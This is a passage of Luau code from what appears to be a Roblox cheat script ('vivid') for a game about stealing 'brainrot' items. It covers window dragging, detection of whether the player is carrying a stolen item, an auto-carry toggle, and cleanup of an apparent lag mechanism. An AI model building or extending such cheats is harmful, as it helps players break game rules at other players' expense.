			win.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
		end
	end)
	globalConns[#globalConns + 1] = UIS.InputEnded:Connect(function(i)
		if i.UserInputType == Enum.UserInputType.MouseButton1 or i.UserInputType == Enum.UserInputType.Touch then
			if dragging then
				saveCfg("pos", { win.Position.X.Scale, win.Position.X.Offset, win.Position.Y.Scale, win.Position.Y.Offset })
			end
			dragging = false
		end
	end)
end

local function isStealing()
	local char = LP.Character
	if not char then return false end
	for _, obj in ipairs({ LP, char }) do
		local a = obj:GetAttribute("Stealing") or obj:GetAttribute("IsStealing")
			or obj:GetAttribute("Carrying") or obj:GetAttribute("HoldingBrainrot")
		if a == true or (type(a) == "string" and a ~= "") then return true end
	end
	for _, child in ipairs(char:GetChildren()) do
		if child:IsA("Tool") then
			local n = string.lower(child.Name)
			if n:find("brainrot") or child:GetAttribute("Brainrot") ~= nil then return true end
		end
	end
	return false
end

RunService.Heartbeat:Connect(function()
	if not autoCarry then
		onCarry = false
		return
	end
	local holding = isStealing()
	if holding and not onCarry then
		onCarry = true
		payloadCache = nil
	elseif not holding and onCarry then
		onCarry = false
		payloadCache = nil
	end
end)

function Packet.Destroy()
	if lagging then stopLagging() end
	for _, c in ipairs(globalConns) do pcall(function() c:Disconnect() end) end
	table.clear(globalConns)
	pcall(function() gui:Destroy() end)
	if _G.__VividPacket == Packet then _G.__VividPacket = nil end
end

gui.Parent = guiParent()
paintIdle()
paintStream()
paintCarry()
updateUI()

print("vivid — UI shell | kids[508] | buffer")